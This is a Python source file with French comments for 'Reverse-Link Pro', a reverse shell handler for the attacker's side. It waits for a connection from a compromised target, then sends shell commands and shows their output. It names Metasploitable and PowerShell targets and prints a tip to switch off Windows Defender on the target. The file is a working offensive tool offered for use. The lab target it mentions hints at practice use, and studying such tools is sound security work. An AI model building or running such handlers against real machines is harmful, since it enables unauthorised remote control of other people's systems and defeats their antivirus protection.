#!/usr/bin/env python3
"""
🛡️ Reverse-Link Pro
Gestionnaire de connexion Reverse Shell (Côté Attaquant).
Compatible Linux (Metasploitable) et Windows (PowerShell).
"""

import socket
import sys
import argparse
import os

# ──────────────────────────────────────────────────────────────
# Couleurs ANSI & Style
# ──────────────────────────────────────────────────────────────
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    RED     = "\033[38;5;196m"
    GREEN   = "\033[38;5;82m"
    YELLOW  = "\033[38;5;226m"
    BLUE    = "\033[38;5;45m"
    PURPLE  = "\033[38;5;135m"
    GRAY    = "\033[38;5;244m"

BANNER = fr"""
{C.PURPLE}  _____                             {C.BLUE} _      _             _  {C.RESET}
{C.PURPLE} |  __ \                           {C.BLUE}| |    (_)           | | {C.RESET}
{C.PURPLE} | |__) |_____   _____ _ __ ___  {C.BLUE} | |     _ _ __   ___| | {C.RESET}
{C.PURPLE} |  _  // _ \ \ / / _ \ '__/ __| {C.BLUE} | |    | | '_ \ / _ \ | {C.RESET}
{C.PURPLE} | | \ \  __/\ V /  __/ |  \__ \ {C.BLUE} | |____| | | | |  __/ | {C.RESET}
{C.PURPLE} |_|  \_\___| \_/ \___|_|  |___/ {C.BLUE} |______|_|_| |_|\___|_| {C.RESET}
{C.GRAY}          Professional Reverse Shell Handler v1.0{C.RESET}
"""

def start_listener(ip, port):
    """Initialise le serveur d'écoute pour recevoir la connexion cible."""
    # Création du socket TCP/IP
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    
    # Option pour pouvoir réutiliser le port immédiatement après fermeture
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server.bind((ip, port))
        server.listen(1)
        print(f" {C.BOLD}[*]{C.RESET} En attente d'une connexion sur {C.YELLOW}{ip}:{port}{C.RESET}...")
        print(f" {C.GRAY}Conseil : Désactivez Windows Defender sur la cible pour le test.{C.RESET}")
        
        # Acceptation de la connexion entrante
        client_socket, client_address = server.accept()
        print(f" {C.GREEN}{C.BOLD}[+]{C.RESET} Connexion établie depuis {C.GREEN}{client_address[0]}{C.RESET} ✔️\n")
        
        while True:
            # Interface de saisie de commande
            command = input(f"{C.BOLD}{C.PURPLE}shell@target{C.RESET}:{C.BLUE}~#{C.RESET} ")
            
            # Gestion de la sortie
            if command.lower() in ["exit", "quit", "terminate"]:
                client_socket.send(b"exit")
                print(f"\n{C.YELLOW}[!] Fermeture de la session.{C.RESET}")
                break
                
            if not command.strip():
                continue
                
            # Envoi de la commande à la machine cible
            client_socket.send(command.encode())
            
            # Réception du résultat (tampon de 4096 octets)
            # On utilise un timeout court pour ne pas bloquer si la commande n'a pas de retour
            client_socket.settimeout(2.0)
            try:
                response = client_socket.recv(16384).decode('latin-1')
                print(response)
            except socket.timeout:
                print(f"{C.GRAY}(Commande envoyée, pas de retour immédiat){C.RESET}")

    except KeyboardInterrupt:
        print(f"\n{C.RED}[!] Interruption par l'utilisateur.{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[!] Erreur : {e}{C.RESET}")
    finally:
        server.close()

def main():
    print(BANNER)
    parser = argparse.ArgumentParser(description="Handler de Reverse Shell")
    parser.add_argument("-l", "--listen", default="0.0.0.0", help="IP d'écoute (défaut: 0.0.0.0)")
    parser.add_argument("-p", "--port", type=int, required=True, help="Port TCP d'écoute")
    args = parser.parse_args()

    # Vérification des privilèges pour les ports privilégiés
    if args.port < 1024 and os.getuid() != 0:
        print(f"{C.RED}[!] Erreur : L'utilisation d'un port < 1024 nécessite les privilèges root.{C.RESET}")
        sys.exit(1)

    start_listener(args.listen, args.port)

if __name__ == "__main__":
    main()
